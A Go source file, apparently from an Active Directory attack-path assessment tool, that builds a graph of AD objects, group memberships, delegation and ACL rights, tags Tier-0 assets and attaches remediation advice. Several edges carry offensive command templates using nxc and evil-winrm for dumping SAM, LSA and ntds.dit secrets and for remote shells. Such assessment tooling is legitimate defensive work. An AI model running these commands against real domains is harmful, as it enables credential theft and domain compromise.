package graph

import (
	"fmt"
	"maps"
	"slices"
	"sort"
	"strconv"
	"strings"

	"github.com/Adarsh-S-R/KeylineAD/internal/acl"
	"github.com/Adarsh-S-R/KeylineAD/internal/adcs"
	"github.com/Adarsh-S-R/KeylineAD/internal/logon"
	"github.com/Adarsh-S-R/KeylineAD/internal/model"
	"github.com/Adarsh-S-R/KeylineAD/internal/relay"
)

// Build constructs an in-memory AD + ADCS attack graph from ScanData and resolves Tier-0 paths.
func Build(data *model.ScanData) *Graph {
	g := build(data)
	if data != nil {
		// Solve Tier-0 shortest paths & choke points
		Analyze(g)
	}
	return g
}

// build makes the objects and edges of the graph, without the paths.
func build(data *model.ScanData) *Graph {
	g := &Graph{SafePoC: true, PoCVersion: pocVersion}
	if data == nil {
		return g
	}

	domainFQDN := ""
	domainSID := ""
	domainDN := ""
	if data.Domain != nil {
		domainFQDN = strings.ToUpper(data.Domain.FQDN)
		domainSID = data.Domain.SID
	}
	if domainFQDN == "" {
		domainFQDN = "UNKNOWN.LOCAL"
	}

	// Multi-domain inputs (a merged BloodHound forest export) carry other domains in
	// ExtraDomains; every object is named and tiered by its own domain.
	md := newMultiDomain(data, domainFQDN)
	isPriv := md.isPriv
	objDomain := md.objDomain

	nodeMap := map[string]*Node{}
	dnToID := map[string]string{}
	hostToID := map[string]string{}
	dcSIDs := map[string]bool{}
	for _, dc := range data.DCs {
		if dc.SID != "" {
			dcSIDs[dc.SID] = true
		}
	}
	edgeSeen := map[string]bool{}

	addNode := func(n Node) {
		if n.ID == "" {
			return
		}
		if existing, ok := nodeMap[n.ID]; ok {
			if n.IsTier0 {
				existing.IsTier0 = true
			}
			if existing.Name == "" {
				existing.Name = n.Name
			}
			if existing.DN == "" {
				existing.DN = n.DN
			}
			// The same object can be listed twice under two DNs (moved between two collections):
			// both lead to it, or memberships recorded under the other DN would be lost.
			if dn := strings.ToLower(n.DN); dn != "" && dnToID[dn] == "" {
				dnToID[dn] = n.ID
			}
			return
		}
		copyNode := n
		nodeMap[n.ID] = &copyNode
		if n.DN != "" {
			dnToID[strings.ToLower(n.DN)] = n.ID
		}
	}

	addEdge := func(src, tgt, kind string, isACL, inherited bool, proof string, poc shellCmd, rem string) {
		if src == "" || tgt == "" || src == tgt {
			return
		}
		key := src + "|" + kind + "|" + tgt
		if edgeSeen[key] {
			return
		}
		edgeSeen[key] = true
		if poc == "" && isACL {
			poc = edgePoC(kind, nodeMap[src], nodeMap[tgt])
		}
		g.Edges = append(g.Edges, Edge{
			ID:          fmt.Sprintf("e-%d", len(g.Edges)+1),
			Source:      src,
			Target:      tgt,
			Kind:        kind,
			IsACL:       isACL,
			Inherited:   inherited,
			Proof:       proof,
			PoC:         string(poc),
			Remediation: rem,
		})
	}

	ensurePrincipalNode := func(sid, name, kind string) string {
		if sid == "" {
			return ""
		}
		if _, ok := nodeMap[sid]; !ok {
			dom, plain := cutBuiltinDomain(sid)
			if name == "" {
				name = acl.WellKnownSIDName(plain)
			}
			if kind == "" || kind == "Unknown" {
				kind = "Group"
			}
			addNode(Node{
				ID:      sid,
				Kind:    kind,
				Name:    name,
				Domain:  objDomain(dom, sid),
				IsTier0: isPriv(sid),
				Enabled: true,
			})
		}
		return sid
	}
	// acePrincipal is the node of the principal of an ACE on the object targetID: a BUILTIN group
	// there is the one of the object's own domain.
	acePrincipal := func(targetID string, ace model.ACE) string {
		sid := ace.PrincipalSID
		if n := nodeMap[targetID]; n != nil && len(md.domains) > 1 && strings.HasPrefix(sid, "S-1-5-32-") {
			// By the DN first: an OU's node carries the first domain, whichever it is in.
			dom := strings.ToUpper(fqdnFromDN(n.DN))
			if _, collected := md.byFQDN[dom]; !collected {
				dom = n.Domain
			}
			sid = md.builtinOf(sid, dom)
		}
		return ensurePrincipalNode(sid, ace.PrincipalName, ace.PrincipalType)
	}

	// Domain Root Node
	if data.Domain != nil {
		domID := domainSID
		if domID == "" {
			domID = "DOMAIN:" + domainFQDN
		}
		domainDN = dnFromFQDN(domainFQDN)
		addNode(Node{
			ID:      domID,
			Kind:    "Domain",
			Name:    domainFQDN,
			DN:      domainDN,
			Domain:  domainFQDN,
			IsTier0: true,
			Enabled: true,
			Props: map[string]any{
				"functionalLevel": data.Domain.DomainFunctionalLevel,
				"maq":             data.Domain.MachineAccountQuota,
				"recycleBin":      data.Domain.IsRecycleBinEnabled,
			},
		})
	}

	// Other collected domains of a multi-domain input: Tier-0 roots like the primary one.
	for _, d := range md.domains {
		if d.primary || d.sid == "" {
			continue
		}
		addNode(Node{ID: d.sid, Kind: "Domain", Name: d.fqdn, DN: d.dn, Domain: d.fqdn, IsTier0: true, Enabled: true,
			Props: map[string]any{"collected": true}})
	}

	// Domain Controllers (Tier-0 Computers)
	dcDNs := map[string]bool{}
	for _, dc := range data.DCs {
		dcDNs[strings.ToLower(dc.DN)] = true
		id := dc.SID
		if id == "" {
			id = "DC:" + strings.ToUpper(dc.Hostname)
		}
		name := dc.Hostname
		if name == "" {
			name = id
		}
		addNode(Node{
			ID:      id,
			Kind:    "Computer",
			Name:    strings.ToUpper(name),
			DN:      dc.DN,
			Domain:  objDomain(dc.Domain, dc.SID),
			IsTier0: true,
			Enabled: true,
			Props: map[string]any{
				"isDC": true,
				"os":   dc.OperatingSystem,
				"rodc": dc.IsRODC,
			},
		})
		if dc.Hostname != "" {
			hostToID[strings.ToLower(dc.Hostname)] = id
			short := strings.Split(strings.ToLower(dc.Hostname), ".")[0]
			dom := objDomain(dc.Domain, dc.SID)
			if _, taken := hostToID[short]; !taken || dom == domainFQDN {
				hostToID[short] = id
			}
			hostToID[short+"."+strings.ToLower(dom)] = id
		}
	}

	// gMSAs get their own node kind; an Accounts entry is a gMSA when data.GMSAs lists it.
	gmsaDN := map[string]bool{}
	gmsaSAM := map[string]bool{}
	for _, gm := range data.GMSAs {
		if gm.DN != "" {
			gmsaDN[strings.ToLower(gm.DN)] = true
		}
		if gm.SAMAccountName != "" {
			gmsaSAM[strings.ToLower(gm.SAMAccountName)] = true
		}
	}
	// protectedIDs are objects that AdminSDHolder protects: they do not inherit ACEs from their
	// OU, so OU control (Contains, inheritable delegations) never reaches them.
	protectedIDs := map[string]bool{}

	// Users. Tier-0 is effective membership of a protected group (Account.IsPrivileged, set by
	// acl.MarkPrivileged) or a privileged RID; a stale adminCount alone is not Tier-0.
	samToAccountID := map[string]string{}
	for _, a := range data.Accounts {
		id := goAccountID(a)
		if a.SAMAccountName != "" {
			samToAccountID[strings.ToLower(a.SAMAccountName)] = id
		}
		if a.IsPrivileged || a.AdminCount > 0 || a.ACLProtected {
			protectedIDs[id] = true
		}
		kind := "User"
		props := map[string]any{
			"hasspn":         len(a.SPNs) > 0,
			"dontreqpreauth": a.UAC&0x400000 != 0,
			"admincount":     a.AdminCount > 0,
			"delegation":     a.DelegationType,
		}
		if gmsaDN[strings.ToLower(a.DN)] || (a.SAMAccountName != "" && gmsaSAM[strings.ToLower(a.SAMAccountName)]) {
			kind = "GMSA"
			props["isGmsa"] = true
		}
		switch a.ManagedType {
		case "gmsa":
			kind = "GMSA"
			props["isGmsa"] = true
		case "dmsa":
			kind = "GMSA"
			props["isDmsa"] = true
		case "smsa":
			props["isSmsa"] = true
		}
		if a.DelegationType == "unconstrained" {
			props["unconstrainedDelegation"] = true
			props["highValue"] = true
		}
		// Entra Connect's connector account holds DCSync rights by design: it is Tier-0.
		connector := model.IsEntraConnectorAccount(a.SAMAccountName)
		if role := model.HybridAccountRole(a.SAMAccountName); role != "" {
			props["hybridRole"] = role
		}
		if a.SourceAnchorSet {
			props["entraSynced"] = true
		}
		aDom := objDomain(a.Domain, a.SID)
		addNode(Node{
			ID:      id,
			Kind:    kind,
			Name:    qualifyName(a.SAMAccountName, aDom),
			DN:      a.DN,
			Domain:  aDom,
			IsTier0: a.IsPrivileged || isPriv(id) || connector,
			Enabled: a.IsEnabled,
			Props:   props,
		})
	}

	// Entra Connect servers, named in the connector account's description: they store the
	// connector's password, so they are Tier-0.
	entraServers := map[string]bool{}
	for _, a := range data.Accounts {
		if a.EntraConnectServer != "" && model.IsEntraConnectorAccount(a.SAMAccountName) {
			entraServers[strings.ToLower(strings.Split(a.EntraConnectServer, ".")[0])] = true
		}
	}

	sccmSystems := model.SCCMSiteSystems(data)

	// Computers. Unconstrained delegation makes a host high value (a coerced DC TGT lands there)
	// but not Tier-0: a path that merely reaches it is not a domain compromise.
	for _, c := range data.Computers {
		if dcDNs[strings.ToLower(c.DN)] {
			continue
		}
		id := goComputerID(c)
		props := map[string]any{
			"os":         c.OperatingSystem,
			"hasLaps":    c.HasLAPS,
			"delegation": c.DelegationType,
		}
		if c.DelegationType == "unconstrained" {
			props["unconstrainedDelegation"] = true
			props["highValue"] = true
		}
		if role, ok := sccmSystems[model.SCCMShortName(c.Name)]; ok {
			props["sccmRole"] = role
			if strings.Contains(role, "site server") {
				// A site server runs code on every SCCM client: high value, and Tier-0 in
				// practice when Tier-0 hosts are SCCM clients (AD cannot show that).
				props["highValue"] = true
			}
		}
		entraServer := entraServers[strings.ToLower(strings.TrimSuffix(c.Name, "$"))]
		if entraServer {
			props["entraConnectServer"] = true
		}
		if role := model.HybridAccountRole(c.Name); role != "" {
			props["hybridRole"] = role
		}
		cDom := objDomain(c.Domain, c.SID)
		if c.ACLProtected {
			protectedIDs[id] = true
		}
		addNode(Node{
			ID:      id,
			Kind:    "Computer",
			Name:    strings.ToUpper(c.Name + "." + cDom),
			DN:      c.DN,
			Domain:  cDom,
			IsTier0: entraServer,
			Enabled: c.IsEnabled,
			Props:   props,
		})
		short := strings.ToLower(strings.TrimSuffix(c.Name, "$"))
		if _, taken := hostToID[short]; !taken || cDom == domainFQDN {
			hostToID[short] = id
		}
		hostToID[short+"."+strings.ToLower(cDom)] = id
	}

	// Groups
	for _, grp := range data.Groups {
		id := md.groupID(grp)
		if grp.IsPrivileged || grp.AdminCount > 0 || grp.ACLProtected {
			protectedIDs[id] = true
		}
		gDom := objDomain(grp.Domain, grp.SID)
		// Group Policy Creator Owners is not Tier-0 (as in BloodHound): it can create GPOs but
		// not link them, so it needs a WriteGPLink right somewhere to matter, which is an edge.
		tier0 := grp.IsPrivileged || isPriv(id) ||
			strings.EqualFold(grp.SAMAccountName, "DnsAdmins")
		addNode(Node{
			ID:      id,
			Kind:    "Group",
			Name:    qualifyName(grp.SAMAccountName, gDom),
			DN:      grp.DN,
			Domain:  gDom,
			IsTier0: tier0,
			Enabled: true,
			Props: map[string]any{
				"admincount": grp.AdminCount > 0,
				"members":    len(grp.Members),
			},
		})
	}

	// Well-known low-priv groups often used as ACL start principals
	for _, d := range md.domains {
		ensurePrincipalNode(d.sid+"-513", "Domain Users@"+d.fqdn, "Group")
		ensurePrincipalNode(d.sid+"-515", "Domain Computers@"+d.fqdn, "Group")
	}
	ensurePrincipalNode("S-1-5-11", "NT AUTHORITY\\Authenticated Users", "Group")
	ensurePrincipalNode("S-1-1-0", "Everyone", "Group")

	// OUs & GPOs
	gpoByGUID := map[string]string{}
	for _, gpo := range data.GPOs {
		id := "GPO:" + strings.Trim(strings.ToUpper(gpo.GUID), "{}")
		// A GPO with both user and computer settings disabled (flags=3) applies
		// nowhere, so its links give no control: it gets a node but no GPLink edges.
		allDisabled := gpo.Flags&3 == 3
		if !allDisabled {
			gpoByGUID[strings.Trim(strings.ToLower(gpo.GUID), "{}")] = id
		}
		addNode(Node{
			ID:      id,
			Kind:    "GPO",
			Name:    gpo.Name,
			DN:      gpo.DN,
			Domain:  domainFQDN,
			IsTier0: false,
			Enabled: !allDisabled,
			Props:   map[string]any{"flags": gpo.Flags},
		})
	}
	for _, ou := range data.OUs {
		id := "OU:" + strings.ToUpper(ou.DN)
		// Where every new DC lands. An OU below it is Tier-0 when a DC is in it (see tierZero).
		isDCs := strings.HasPrefix(strings.ToLower(ou.DN), "ou=domain controllers,dc=")
		addNode(Node{
			ID:      id,
			Kind:    "OU",
			Name:    ou.Name,
			DN:      ou.DN,
			Domain:  domainFQDN,
			IsTier0: isDCs,
			Enabled: true,
		})
		enforced := map[string]bool{}
		for _, l := range ou.GPLinks {
			if l.Enforced && !l.Disabled {
				enforced[strings.Trim(strings.ToLower(l.GUID), "{}")] = true
			}
		}
		for _, rawGUID := range ou.LinkedGPOs {
			clean := strings.Trim(strings.ToLower(rawGUID), "{}")
			if gpoID, ok := gpoByGUID[clean]; ok {
				proof := "GPO linked to OU " + ou.Name
				if enforced[clean] {
					proof += " (enforced: applies even below OUs that block inheritance)"
				}
				addEdge(gpoID, id, "GPLink", false, false, proof,
					gpoLinkPoC(nodeMap[gpoID]),
					"Restrict Edit/Write rights on linked GPO and OU")
			}
		}
	}
	// Domain-root links: a GPO linked here applies to every computer and user in
	// the domain (unless an OU blocks inheritance and the link is not enforced).
	if data.Domain != nil {
		domID := domainSID
		if domID == "" {
			domID = "DOMAIN:" + domainFQDN
		}
		for _, l := range data.DomainGPLinks {
			if l.Disabled {
				continue
			}
			clean := strings.Trim(strings.ToLower(l.GUID), "{}")
			if gpoID, ok := gpoByGUID[clean]; ok {
				proof := "GPO linked to the domain root " + domainFQDN
				if l.Enforced {
					proof += " (enforced)"
				}
				addEdge(gpoID, domID, "GPLink", false, false, proof,
					gpoLinkPoC(nodeMap[gpoID]),
					"Restrict Edit/Write rights on domain-linked GPOs to Tier-0 admins")
			}
		}
	}

	for _, d := range md.domains {
		if d.primary || d.sid == "" {
			continue
		}
		for _, l := range d.gpLinks {
			if l.Disabled {
				continue
			}
			if gpoID, ok := gpoByGUID[strings.Trim(strings.ToLower(l.GUID), "{}")]; ok {
				addEdge(gpoID, d.sid, "GPLink", false, false, "GPO linked to the domain root "+d.fqdn,
					gpoLinkPoC(nodeMap[gpoID]),
					"Restrict Edit/Write rights on domain-linked GPOs to Tier-0 admins")
			}
		}
	}

	pc := &postCtx{data: data, g: g, nodeMap: nodeMap, dnToID: dnToID, hostToID: hostToID, protected: protectedIDs,
		md: md, addEdge: addEdge, ensure: ensurePrincipalNode, addNode: addNode}
	pc.addContainerNodes()

	// OU Contains edges (OU -> child OU / User / Computer / Group). Iterate in sorted ID order so
	// edge IDs are stable from one build to the next. AdminSDHolder-protected objects do not
	// inherit their OU's ACEs, so control of the OU does not reach them.
	for _, nid := range goSortedNodeIDs(nodeMap) {
		n := nodeMap[nid]
		if n.DN == "" || protectedIDs[n.ID] {
			continue
		}
		if n.Kind != "OU" && n.Kind != "User" && n.Kind != "Computer" && n.Kind != "Group" && n.Kind != "GMSA" {
			continue
		}
		parentDN := parentDNOf(n.DN)
		if parentDN == "" {
			continue
		}
		if ouID, ok := dnToID[strings.ToLower(parentDN)]; ok && ouID != n.ID {
			if parentNode := nodeMap[ouID]; parentNode != nil && parentNode.Kind == "OU" {
				addEdge(ouID, n.ID, "Contains", false, false,
					"OU container governs "+n.Name,
					"",
					"Keep Tier-0 accounts and servers isolated in protected Tier-0 OUs")
			}
		}
	}

	// MemberOf edges (Account.MemberOf + primaryGroupID + Computer.MemberOf + Group.Members)
	memberEdgeMeta := func(tgtID, defaultProof string) (proof string, poc shellCmd, rem string) {
		switch tgtID {
		case "S-1-5-32-551":
			return "Backup Operators grants SeBackupPrivilege (SAM/SYSTEM/ntds.dit extraction on DCs)",
				"nxc smb <dc> -u '<user>' -p '<pass>' -M backup_operator",
				"Remove non-essential accounts from Builtin Backup Operators"
		case "S-1-5-32-580":
			return "Grants WinRM / PowerShell Remoting access (TCP 5985)",
				"evil-winrm -i <dc> -u '<user>' -p '<pass>'",
				"Restrict Remote Management Users membership to authorized administrators"
		default:
			return defaultProof, "", ""
		}
	}
	if rmID := "S-1-5-32-580"; nodeMap[rmID] != nil {
		if nodeMap[rmID].Props == nil {
			nodeMap[rmID].Props = map[string]any{}
		}
		nodeMap[rmID].Props["winrm"] = true
	}
	addMemberEdge := func(src, tgt, defaultProof string) {
		proof, poc, rem := memberEdgeMeta(tgt, defaultProof)
		addEdge(src, tgt, "MemberOf", false, false, proof, poc, rem)
	}

	for _, a := range data.Accounts {
		src := goAccountID(a)
		if dsid := md.domainSIDFor(a.SID); a.PrimaryGroupID > 0 && dsid != "" {
			pgSID := fmt.Sprintf("%s-%d", dsid, a.PrimaryGroupID)
			ensurePrincipalNode(pgSID, "", "Group")
			addMemberEdge(src, pgSID, "Primary group membership")
		}
		for _, grpDN := range a.MemberOf {
			if tgt, ok := dnToID[strings.ToLower(grpDN)]; ok {
				addMemberEdge(src, tgt, "Direct group membership")
			}
		}
	}
	for _, c := range data.Computers {
		src := goComputerID(c)
		if dsid := md.domainSIDFor(c.SID); c.PrimaryGroupID > 0 && dsid != "" {
			pgSID := fmt.Sprintf("%s-%d", dsid, c.PrimaryGroupID)
			ensurePrincipalNode(pgSID, "", "Group")
			addMemberEdge(src, pgSID, "Computer primary group membership")
		}
		for _, grpDN := range c.MemberOf {
			if tgt, ok := dnToID[strings.ToLower(grpDN)]; ok {
				addMemberEdge(src, tgt, "Computer group membership")
			}
		}
	}
	for _, grp := range data.Groups {
		tgt := md.groupID(grp)
		for _, memDN := range grp.Members {
			if src, ok := dnToID[strings.ToLower(memDN)]; ok {
				addMemberEdge(src, tgt, "Group member attribute")
			} else if strings.HasPrefix(strings.ToUpper(memDN), "S-1-") {
				// A member known only by SID: a well-known principal (Authenticated Users,
				// INTERACTIVE) or an object outside the collected data (foreign security principal).
				addMemberEdge(ensurePrincipalNode(memDN, "", ""), tgt, "Group member attribute (by SID)")
			}
		}
	}

	// Delegation edges (Constrained + RBCD)
	resolveSPNTarget := func(spn, src string) string {
		// BloodHound-style data may carry the target computer's SID instead of an SPN.
		if strings.HasPrefix(strings.ToUpper(spn), "S-1-") {
			if nodeMap[spn] == nil {
				// A delegation target that was not collected (deleted, or in another domain):
				// keep it as a computer node, as BloodHound does, so the right stays visible.
				ensurePrincipalNode(spn, "", "Computer")
			}
			return spn
		}
		parts := strings.Split(spn, "/")
		if len(parts) < 2 {
			return ""
		}
		host := strings.ToLower(strings.Split(parts[1], ":")[0])
		if id, ok := hostToID[host]; ok && strings.Contains(host, ".") {
			return id
		}
		short := strings.Split(host, ".")[0]
		// Several domains can have a host of that name: the one in the account's own domain is meant.
		if n := nodeMap[src]; n != nil {
			if id, ok := hostToID[short+"."+strings.ToLower(n.Domain)]; ok {
				return id
			}
		}
		return hostToID[short]
	}

	for _, a := range data.Accounts {
		src := goAccountID(a)
		t2a4d := "Constrained without T2A4D"
		if a.UAC&0x1000000 != 0 {
			t2a4d = "Protocol Transition T2A4D"
		}
		for _, spn := range a.AllowedToDelegateTo {
			if tgt := resolveSPNTarget(spn, src); tgt != "" {
				addEdge(src, tgt, "AllowedToDelegate", false, false,
					fmt.Sprintf("msDS-AllowedToDelegateTo=%s [%s]", spn, t2a4d),
					delegatePoC(spn, nodeMap[src]),
					"Remove unconstrained/protocol-transition delegation or mark targets sensitive")
			}
		}
		for _, allowedSID := range a.AllowedToActPrincipals {
			srcID := ensurePrincipalNode(allowedSID, "", "")
			addEdge(srcID, src, "AllowedToAct", true, false,
				"msDS-AllowedToActOnBehalfOfOtherIdentity RBCD ACE",
				"",
				"Clear msDS-AllowedToActOnBehalfOfOtherIdentity on target object")
		}
	}
	for _, c := range data.Computers {
		src := goComputerID(c)
		if dcDNs[strings.ToLower(c.DN)] {
			src = goDCIDForDN(data.DCs, c.DN, src)
		}
		t2a4d := "Constrained without T2A4D"
		if c.UAC&0x1000000 != 0 {
			t2a4d = "Protocol Transition T2A4D"
		}
		for _, spn := range c.AllowedToDelegateTo {
			if tgt := resolveSPNTarget(spn, src); tgt != "" {
				addEdge(src, tgt, "AllowedToDelegate", false, false,
					fmt.Sprintf("msDS-AllowedToDelegateTo=%s [%s]", spn, t2a4d),
					delegatePoC(spn, nodeMap[src]),
					"Restrict constrained delegation targets or enable Protected Users")
			}
		}
		for _, allowedSID := range c.AllowedToActPrincipals {
			srcID := ensurePrincipalNode(allowedSID, "", "")
			addEdge(srcID, src, "AllowedToAct", true, false,
				"msDS-AllowedToActOnBehalfOfOtherIdentity RBCD ACE",
				"",
				"Clear msDS-AllowedToActOnBehalfOfOtherIdentity on computer object")
		}
	}
	// A live LDAP scan keeps DC accounts out of data.Computers and stores their RBCD list on the
	// DomainController; add those edges unless the same DC also came in as a computer above.
	compDNs := make(map[string]bool, len(data.Computers))
	for _, c := range data.Computers {
		compDNs[strings.ToLower(c.DN)] = true
	}
	for _, dc := range data.DCs {
		if len(dc.AllowedToActPrincipals) == 0 || (dc.DN != "" && compDNs[strings.ToLower(dc.DN)]) {
			continue
		}
		dst := goDCIDForDN(data.DCs, dc.DN, "")
		if dst == "" {
			dst = dc.SID
			if dst == "" {
				dst = "DC:" + strings.ToUpper(dc.Hostname)
			}
		}
		for _, allowedSID := range dc.AllowedToActPrincipals {
			srcID := ensurePrincipalNode(allowedSID, "", "")
			addEdge(srcID, dst, "AllowedToAct", true, false,
				"msDS-AllowedToActOnBehalfOfOtherIdentity RBCD ACE on a domain controller",
				"",
				"Clear msDS-AllowedToActOnBehalfOfOtherIdentity on the domain controller account")
		}
	}

	// gMSA retrieval edges (attach to existing account node when present in data.Accounts)
	for _, gmsa := range data.GMSAs {
		tgt := ""
		if gmsa.DN != "" {
			tgt = dnToID[strings.ToLower(gmsa.DN)]
		}
		if tgt == "" {
			tgt = "GMSA:" + strings.ToUpper(gmsa.SAMAccountName)
			addNode(Node{
				ID:      tgt,
				Kind:    "GMSA",
				Name:    qualifyName(gmsa.SAMAccountName, domainFQDN),
				DN:      gmsa.DN,
				Domain:  domainFQDN,
				IsTier0: false,
				Enabled: true,
				Props:   map[string]any{"isGmsa": true},
			})
		} else if existing, ok := nodeMap[tgt]; ok {
			if existing.Props == nil {
				existing.Props = map[string]any{}
			}
			existing.Props["isGmsa"] = true
			if existing.Kind == "User" {
				existing.Kind = "GMSA"
			}
		}
		for _, sid := range gmsa.PrincipalsAllowedToRetrieve {
			srcID := ensurePrincipalNode(sid, "", "")
			addEdge(srcID, tgt, "ReadGMSAPassword", true, false,
				"msDS-GroupMSAMembership allows password retrieval",
				"",
				"Tighten PrincipalsAllowedToRetrieveManagedPassword on gMSA")
		}
	}

	// Owner rights: BlockOwnerImplicitRights (dSHeuristics char 29) and OWNER
	// RIGHTS ACEs decide what an owner, or someone who can take ownership, gets.
	blockOwnerImplicit := acl.BlockOwnerImplicitRights(data.DSHeuristics)
	ownerKind := func(targetID, targetKind string) string {
		if n := nodeMap[targetID]; n != nil {
			if n.Kind == "Computer" {
				return "computer"
			}
			for _, p := range []string{"isGmsa", "isDmsa", "isSmsa"} {
				if set, _ := n.Props[p].(bool); set {
					return "gmsa"
				}
			}
		}
		return targetKind
	}
	// limitedKinds lists the abusable edge kinds that OWNER RIGHTS grants give.
	limitedKinds := func(targetKind, targetName string, grants []model.ACE) []string {
		seen := map[string]bool{}
		var kinds []string
		for _, grant := range grants {
			for _, a := range acl.ExpandPropertySet(grant) {
				if k, _ := classifyACE(targetKind, targetName, a); k != "" && k != "WriteOwner" && !seen[k] {
					seen[k] = true
					kinds = append(kinds, k)
				}
			}
		}
		return kinds
	}
	skipPrincipal := func(sid string) bool {
		switch sid {
		case acl.OwnerRightsSID, "S-1-3-0", "S-1-5-18", "S-1-5-10": // OWNER RIGHTS, CREATOR OWNER, SYSTEM and SELF are not attackers
			return true
		}
		return sid == "" || dcSIDs[sid] || isPriv(sid)
	}
	// skipOn is skipPrincipal for a right on the object with the given DN: the admins of another
	// forest are Tier-0 there, not here.
	skipOn := func(sid, dn string) bool {
		return skipPrincipal(sid) && !md.foreignTo(sid, dn)
	}
	// aceProof describes an ACE on a target. All extended rights on a member computer mean its LAPS
	// password; a DC has none, but Reset Password applies to computer objects too.
	aceProof := func(kind, targetID, proof string) string {
		if n := nodeMap[targetID]; kind == "AllExtendedRights" && n != nil && n.Props["isDC"] == true {
			return proof + "; this includes Reset Password on the DC's own account, and whoever knows that password can replicate the domain's secrets"
		}
		return proof
	}
	nodeDN := func(id string) string {
		if n := nodeMap[id]; n != nil {
			return n.DN
		}
		return ""
	}

	// Helper to emit ACL attack edges from parsed ACEs, plus the owner's edge
	// when ownerSID is known.
	emitACLAttackEdges := func(targetID, targetName, targetKind string, aces []model.ACE, ownerSID string) {
		objKind := ownerKind(targetID, targetKind)
		targetDN := nodeDN(targetID)
		for _, ace := range expandPropertySets(aces) {
			if !ace.IsAllow || skipOn(ace.PrincipalSID, targetDN) {
				continue
			}
			// CA host computer account owns/manages its CA service by default.
			if targetKind == "ca" && ace.PrincipalType == "Computer" {
				continue
			}
			srcID := acePrincipal(targetID, ace)
			kind, rem := classifyACE(targetKind, targetName, ace)
			if kind == "" {
				continue
			}
			// Template enrollment only matters together with CA enroll rights and NTAuth; the
			// ADCS block below emits those Enroll edges, so a bare template ACE must not.
			if kind == "Enroll" && targetKind == "template" {
				continue
			}
			proof := aceLabel(ace.Rights, ace.ObjectType, targetName)
			if kind == "WriteOwner" {
				ok, limited := acl.WriteOwnerLeadsToControl(objKind, aces, blockOwnerImplicit)
				if !ok {
					continue // taking ownership gives nothing here
				}
				if limited != nil {
					kinds := limitedKinds(targetKind, targetName, limited)
					if len(kinds) == 0 {
						continue
					}
					kind = "WriteOwnerLimitedRights"
					proof += "; as owner it would only get the OWNER RIGHTS grants: " + strings.Join(kinds, ", ")
				}
			}
			addEdge(srcID, targetID, kind, true, ace.IsInherited, aceProof(kind, targetID, proof), "", rem)
		}
		if ownerSID == "" || skipOn(ownerSID, targetDN) {
			return
		}
		if n := nodeMap[ownerSID]; n != nil && n.IsTier0 && !md.foreignTo(ownerSID, targetDN) {
			return
		}
		access := acl.EffectiveOwnerAccess(objKind, aces, blockOwnerImplicit, false)
		srcID := ensurePrincipalNode(ownerSID, "", "")
		if access.Implicit {
			addEdge(srcID, targetID, "Owns", true, false,
				"Owner of "+targetName+": implicit READ_CONTROL and WRITE_DAC (can grant itself full control)",
				"",
				"Set the owner of "+targetName+" to Domain Admins; for computers, consider enforcing BlockOwnerImplicitRights")
			return
		}
		if kinds := limitedKinds(targetKind, targetName, access.Limited); len(kinds) > 0 {
			addEdge(srcID, targetID, "OwnsLimitedRights", true, false,
				"Owner of "+targetName+" but "+access.Reason+"; the owner still gets: "+strings.Join(kinds, ", "),
				cmdf("Abuse the OWNER RIGHTS grant on '%s' (%s)", targetName, shellCmd(strings.Join(kinds, ", "))),
				"Remove or narrow the OWNER RIGHTS ACE on "+targetName+" and set a Tier-0 owner")
		}
	}

	// Owners recorded in ObjectACLs also apply to OU, GPO and DC objects whose ACEs come from
	// their own collection step.
	ownerByDN := map[string]string{}
	for _, objACL := range data.ACLs {
		if objACL.OwnerSID != "" {
			ownerByDN[strings.ToLower(objACL.ObjectDN)] = objACL.OwnerSID
		}
	}

	// ObjectACLs (Domain root, AdminSDHolder, PKI containers, privileged users/groups)
	for _, objACL := range data.ACLs {
		switch objACL.ObjectType {
		case "pkiother", "schemaobject", "kds", "dfsr":
			continue // judged by their own rules; no edge says what control over them leads to
		}
		tgtID := dnToID[strings.ToLower(objACL.ObjectDN)]
		tgtName := objACL.ObjectDN
		if tgtID == "" {
			tgtID = "ACL:" + strings.ToUpper(objACL.ObjectDN)
			kind := "Container"
			if objACL.ObjectType == "domain" && domainSID != "" {
				tgtID = domainSID
				kind = "Domain"
			}
			addNode(Node{
				ID:      tgtID,
				Kind:    kind,
				Name:    shortDNName(objACL.ObjectDN),
				DN:      objACL.ObjectDN,
				Domain:  domainFQDN,
				IsTier0: objACL.ObjectType == "domain" || objACL.ObjectType == "adminsdholder" || objACL.ObjectType == "pki",
				Enabled: true,
			})
			tgtName = nodeMap[tgtID].Name
		} else if n, ok := nodeMap[tgtID]; ok {
			tgtName = n.Name
			if objACL.ObjectType == "domain" || objACL.ObjectType == "adminsdholder" || objACL.ObjectType == "pki" {
				n.IsTier0 = true // a container node made earlier for the same DN
			}
		}
		emitACLAttackEdges(tgtID, tgtName, objACL.ObjectType, objACL.ACEs, objACL.OwnerSID)
	}

	for _, dc := range data.DCs {
		id := dc.SID
		if id == "" {
			id = "DC:" + strings.ToUpper(dc.Hostname)
		}
		owner := ownerByDN[strings.ToLower(dc.DN)]
		if owner == "" {
			owner = dc.OwnerSID // a scan without --all-acls has it only on the DC
		}
		emitACLAttackEdges(id, dc.Hostname, "computer", dc.ACEs, owner)
	}

	// Host-level access & active session edges (AdminTo, CanRDP, CanPSRemote, ExecuteDCOM, HasSession)
	resolveSessionUser := func(raw string) string {
		s := strings.TrimSpace(raw)
		if s == "" || strings.EqualFold(s, "ANONYMOUS LOGON") {
			return ""
		}
		if strings.HasPrefix(strings.ToUpper(s), "S-1-") {
			return ensurePrincipalNode(s, "", "User")
		}
		if idx := strings.LastIndex(s, `\`); idx >= 0 {
			s = s[idx+1:]
		}
		if idx := strings.Index(s, "@"); idx >= 0 {
			s = s[:idx]
		}
		if strings.HasSuffix(s, "$") {
			return ""
		}
		return samToAccountID[strings.ToLower(s)]
	}
	emitHostAccess := func(hostID, hostName string, admins, rdp, psr, dcom, sessions []string) {
		addHostPriv := func(sids []string, kind, proof string, poc shellCmd, rem string) {
			for _, sid := range sids {
				if sid == "" || sid == hostID || isPriv(sid) && !md.foreignTo(sid, nodeDN(hostID)) {
					continue
				}
				srcID := ensurePrincipalNode(sid, "", "")
				addEdge(srcID, hostID, kind, false, false, proof, poc, rem)
			}
		}
		addHostPriv(admins, "AdminTo",
			"Member of local Administrators on "+hostName,
			cmdf("nxc smb %s -u '<user>' -p '<pass>' --sam --lsa", hostName),
			"Remove non-Tier0 groups/users from local Administrators on "+hostName)
		addHostPriv(rdp, "CanRDP",
			"Member of Remote Desktop Users on "+hostName,
